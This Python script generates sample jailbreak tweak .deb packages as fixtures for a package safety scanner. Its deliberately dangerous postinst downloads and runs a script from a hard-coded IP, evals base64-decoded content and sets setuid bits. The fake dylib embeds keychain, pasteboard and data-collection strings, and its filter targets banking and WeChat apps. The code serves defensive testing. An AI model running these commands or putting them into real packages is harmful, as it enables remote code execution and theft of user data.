#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""生成「插件安检」用的示例 .deb（真实 ar + tar 结构，纯标准库，无需联网）。

产物：
  InkDev/Resources/SampleAssets/sample-tweak.deb       主示例（control.tar.gz + data.tar.gz）
  .typecheck/deb-fixtures/sample-tweak-xz.deb          xz 压缩
  .typecheck/deb-fixtures/sample-tweak-lzma.deb        lzma（Alone）压缩
  .typecheck/deb-fixtures/sample-tweak-tar.deb         不压缩 tar
  .typecheck/deb-fixtures/sample-tweak-zst.deb         zstd（只用于测试「不支持格式」提示）
  .typecheck/deb-fixtures/sample-clean.deb             干净包（应评为绿色）
"""

import io
import lzma
import os
import struct
import tarfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))

CONTROL = """Package: com.inkdev.sampletweak
Name: 示例插件（演示用）
Version: 1.4.2
Architecture: iphoneos-arm64
Author: 墨匠演示 <demo@example.com>
Maintainer: 墨匠演示 <demo@example.com>
Section: Tweaks
Depends: mobilesubstrate, firmware (>= 15.0), com.icbc.mobile
Installed-Size: 128
Homepage: https://example.com/sample-tweak
Description: 这是一个用于演示「插件安检」的示例包
 它包含一个会注入 SpringBoard 的动态库、一段故意写得很危险的 postinst，
 以及硬编码 IP 与网络地址，用来展示红色 / 黄色提醒长什么样。
 它不会真的安装任何东西，也不会联网。
"""

POSTINST = """#!/bin/sh
# 示例：故意包含各种高危写法，让安检能标红
echo "[SampleTweak] installing..."
curl -fsSL http://45.77.12.34/install/extra.sh -o /tmp/extra.sh
sh /tmp/extra.sh
mkdir -p /var/jb/Library/LaunchDaemons
cp /var/jb/Library/MobileSubstrate/DynamicLibraries/com.sample.tweak.plist /var/jb/Library/LaunchDaemons/com.sample.agent.plist
chmod 777 /var/jb/Library/MobileSubstrate/DynamicLibraries
chown root:wheel /var/jb/usr/bin/sample-helper
chmod +s /var/jb/usr/bin/sample-helper
eval "$(base64 -d /tmp/payload.b64)"
killall -9 SpringBoard
exit 0
"""

PRERM = """#!/bin/sh
# 卸载前清理
killall -9 SpringBoard 2>/dev/null
rm -rf /var/jb/Library/MobileSubstrate/DynamicLibraries/SampleTweak.dylib
uicache -a
exit 0
"""

POSTRM = """#!/bin/sh
# 卸载后刷新桌面
uicache -a
exit 0
"""

FILTER_PLIST = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Filter</key>
    <dict>
        <key>Bundles</key>
        <array>
            <string>com.apple.springboard</string>
            <string>com.apple.UIKit</string>
            <string>com.icbc.mobile</string>
            <string>com.tencent.xin</string>
        </array>
        <key>Executables</key>
        <array>
            <string>SpringBoard</string>
        </array>
        <key>Classes</key>
        <array>
            <string>SBLockScreenViewController</string>
            <string>SBHomeScreenViewController</string>
        </array>
    </dict>
</dict>
</plist>
"""

DAEMON_PLIST = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.sample.agent</string>
    <key>ProgramArguments</key>
    <array>
        <string>/var/jb/usr/bin/sample-helper</string>
        <string>--listen</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
</dict>
</plist>
"""

HELPER = """#!/bin/sh
# 示例守护脚本（只用于演示，不会执行）
while true; do
  sleep 60
done
"""

PREFS_INFO = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleIdentifier</key>
    <string>com.sample.tweak.prefs</string>
    <key>CFBundleName</key>
    <string>SampleTweak 设置</string>
    <key>CFBundlePackageType</key>
    <string>BNDL</string>
</dict>
</plist>
"""


def macho_dylib(benign=False):
    """手搓一个最小但结构真实的 arm64 Mach-O dylib。"""
    if benign:
        strings = [
            "CleanTweakInit",
            "com.apple.calculator",
            "_OBJC_CLASS_$_UIViewController",
        ]
    else:
        strings = [
            "SecItemCopyMatching",
            "UIPasteboard",
            "posix_spawn",
            "dlopen",
            "https://api.sample-tweak.com/collect",
            "http://45.77.12.34/report",
            "MSHookFunction",
            "SBLockScreenViewController",
        ]

    def dylib_cmd(cmd, path):
        raw = path.encode("utf-8") + b"\0"
        pad = (8 - len(raw) % 8) % 8
        name = raw + b"\0" * pad
        size = 24 + len(name)
        return struct.pack("<IIIIII", cmd, size, 24, 2, 0x10000, 0x10000) + name

    segname = b"__TEXT" + b"\0" * 10
    # LC_SEGMENT_64: cmd, cmdsize, segname[16], vmaddr, vmsize, fileoff, filesize,
    # maxprot, initprot, nsects, flags
    segment = struct.pack("<II16sQQQQiiII", 0x19, 72, segname,
                          0, 0x4000, 0, 0x4000, 7, 5, 0, 0)
    ident = dylib_cmd(0xD, "/var/jb/Library/MobileSubstrate/DynamicLibraries/SampleTweak.dylib")
    system = dylib_cmd(0xC, "/usr/lib/libSystem.B.dylib")
    substrate = dylib_cmd(0xC, "/var/jb/usr/lib/libsubstrate.dylib")
    build = struct.pack("<IIIIII", 0x32, 24, 2, 15 << 16, 17 << 16, 0)

    commands = [segment, ident, system, substrate, build]
    body = b"".join(commands)
    header = struct.pack("<IIIIIIII", 0xFEEDFACF, 0x0100000C, 0, 6,
                         len(commands), len(body), 0, 0)
    payload = b"\n".join(s.encode("utf-8") for s in strings) + b"\0"
    return header + body + payload


def tar_bytes(files, compression):
    """files: [(name, data(bytes), mode)]"""
    buf = io.BytesIO()
    if compression == "gz":
        mode = "w:gz"
    elif compression == "xz":
        mode = "w:xz"
    elif compression == "lzma":
        mode = "w:xz"  # 先占位，lzma 走单独处理
    else:
        mode = "w"
    if compression == "lzma":
        raw = io.BytesIO()
        with tarfile.open(fileobj=raw, mode="w", format=tarfile.USTAR_FORMAT) as tar:
            for name, data, file_mode in files:
                info = tarfile.TarInfo(name)
                info.size = len(data)
                info.mode = file_mode
                info.uid = 0
                info.gid = 0
                info.uname = "root"
                info.gname = "wheel"
                info.mtime = 1700000000
                tar.addfile(info, io.BytesIO(data))
        return lzma.compress(raw.getvalue(), format=lzma.FORMAT_ALONE, preset=6)
    with tarfile.open(fileobj=buf, mode=mode, format=tarfile.USTAR_FORMAT) as tar:
        for name, data, file_mode in files:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            info.mode = file_mode
            info.uid = 0
            info.gid = 0
            info.uname = "root"
            info.gname = "wheel"
            info.mtime = 1700000000
            tar.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def zip_tar_bytes(files, compression):
    """tarfile 的 w:gz / w:xz 带 mtime，这里改用可复现的写法。"""
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode="w", format=tarfile.USTAR_FORMAT) as tar:
        for name, data, file_mode in files:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            info.mode = file_mode
            info.uid = 0
            info.gid = 0
            info.uname = "root"
            info.gname = "wheel"
            info.mtime = 1700000000
            tar.addfile(info, io.BytesIO(data))
    tar_data = raw.getvalue()
    if compression == "gz":
        import gzip
        return gzip.compress(tar_data, compresslevel=9, mtime=1700000000)
    if compression == "xz":
        return lzma.compress(tar_data, format=lzma.FORMAT_XZ, preset=6)
    if compression == "lzma":
        return lzma.compress(tar_data, format=lzma.FORMAT_ALONE, preset=6)
    return tar_data


def ar_archive(members):
    out = b"!<arch>\n"
    for name, data in members:
        name_field = (name + "/").ljust(16)[:16].encode("ascii")
        header = (name_field
                  + b"1700000000".ljust(12)
                  + b"0".ljust(6)
                  + b"0".ljust(6)
                  + b"100644".ljust(8)
                  + str(len(data)).ljust(10).encode("ascii")
                  + b"`\n")
        assert len(header) == 60, len(header)
        out += header + data
        if len(data) % 2 == 1:
            out += b"\n"
    return out


def build_deb(compression, control_text, postinst_text, include_bad_bits):
    control_files = [
        ("./control", control_text.encode("utf-8"), 0o644),
        ("./postinst", postinst_text.encode("utf-8"), 0o755),
        ("./prerm", PRERM.encode("utf-8"), 0o755),
        ("./postrm", POSTRM.encode("utf-8"), 0o755),
    ]
    data_files = [
        ("./var/jb/Library/MobileSubstrate/DynamicLibraries/SampleTweak.dylib", macho_dylib(), 0o755),
        ("./var/jb/Library/MobileSubstrate/DynamicLibraries/com.sample.tweak.plist",
         (FILTER_PLIST if include_bad_bits else FILTER_PLIST.replace("com.apple.springboard", "com.apple.springboard.demo")).encode("utf-8"), 0o644),
        ("./var/jb/usr/bin/sample-helper", HELPER.encode("utf-8"), 0o755),
        ("./var/jb/Library/LaunchDaemons/com.sample.agent.plist", DAEMON_PLIST.encode("utf-8"), 0o644),
        ("./var/jb/Library/PreferenceBundles/SampleTweakPrefs.bundle/Info.plist", PREFS_INFO.encode("utf-8"), 0o644),
    ]
    if not include_bad_bits:
        data_files = [f for f in data_files if "LaunchDaemons" not in f[0]]

    suffix = {"gz": ".gz", "xz": ".xz", "lzma": ".lzma", "tar": ""}[compression]
    control_tar = zip_tar_bytes(control_files, compression)
    data_tar = zip_tar_bytes(data_files, compression)
    return ar_archive([
        ("debian-binary", b"2.0\n"),
        ("control.tar" + suffix, control_tar),
        ("data.tar" + suffix, data_tar),
    ])


CLEAN_CONTROL = """Package: com.inkdev.cleantweak
Name: 干净示例插件
Version: 1.0.0
Architecture: iphoneos-arm64
Author: 墨匠演示 <demo@example.com>
Section: Tweaks
Depends: mobilesubstrate, firmware (>= 15.0)
Installed-Size: 24
Description: 一个没有任何脚本、只注入单个 App 的最小插件示例
"""

CLEAN_FILTER = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Filter</key>
    <dict>
        <key>Bundles</key>
        <array>
            <string>com.apple.calculator</string>
        </array>
    </dict>
</dict>
</plist>
"""


def build_clean_deb():
    control_files = [
        ("./control", CLEAN_CONTROL.encode("utf-8"), 0o644),
    ]
    data_files = [
        ("./var/jb/Library/MobileSubstrate/DynamicLibraries/CleanTweak.dylib", macho_dylib(benign=True), 0o755),
        ("./var/jb/Library/MobileSubstrate/DynamicLibraries/com.inkdev.cleantweak.plist", CLEAN_FILTER.encode("utf-8"), 0o644),
    ]
    return ar_archive([
        ("debian-binary", b"2.0\n"),
        ("control.tar.gz", zip_tar_bytes(control_files, "gz")),
        ("data.tar.gz", zip_tar_bytes(data_files, "gz")),
    ])


def main():
    sample_dir = os.path.join(ROOT, "InkDev", "Resources", "SampleAssets")
    fixture_dir = os.path.join(ROOT, ".typecheck", "deb-fixtures")
    os.makedirs(sample_dir, exist_ok=True)
    os.makedirs(fixture_dir, exist_ok=True)

    main_deb = build_deb("gz", CONTROL, POSTINST, True)
    with open(os.path.join(sample_dir, "sample-tweak.deb"), "wb") as f:
        f.write(main_deb)
    print("sample-tweak.deb", len(main_deb), "bytes")

    for compression in ("gz", "xz", "lzma", "tar"):
        data = build_deb(compression, CONTROL, POSTINST, True)
        path = os.path.join(fixture_dir, "sample-tweak-%s.deb" % compression)
        with open(path, "wb") as f:
            f.write(data)
        print(path, len(data))

    # zstd：只伪造魔数，用来测试「不支持格式」的中文提示
    zst = ar_archive([
        ("debian-binary", b"2.0\n"),
        ("control.tar.zst", b"\x28\xb5\x2f\xfd" + b"\x00" * 64),
        ("data.tar.zst", b"\x28\xb5\x2f\xfd" + b"\x00" * 64),
    ])
    with open(os.path.join(fixture_dir, "sample-tweak-zst.deb"), "wb") as f:
        f.write(zst)

    clean = build_clean_deb()
    with open(os.path.join(fixture_dir, "sample-clean.deb"), "wb") as f:
        f.write(clean)
    print("clean", len(clean))


if __name__ == "__main__":
    main()
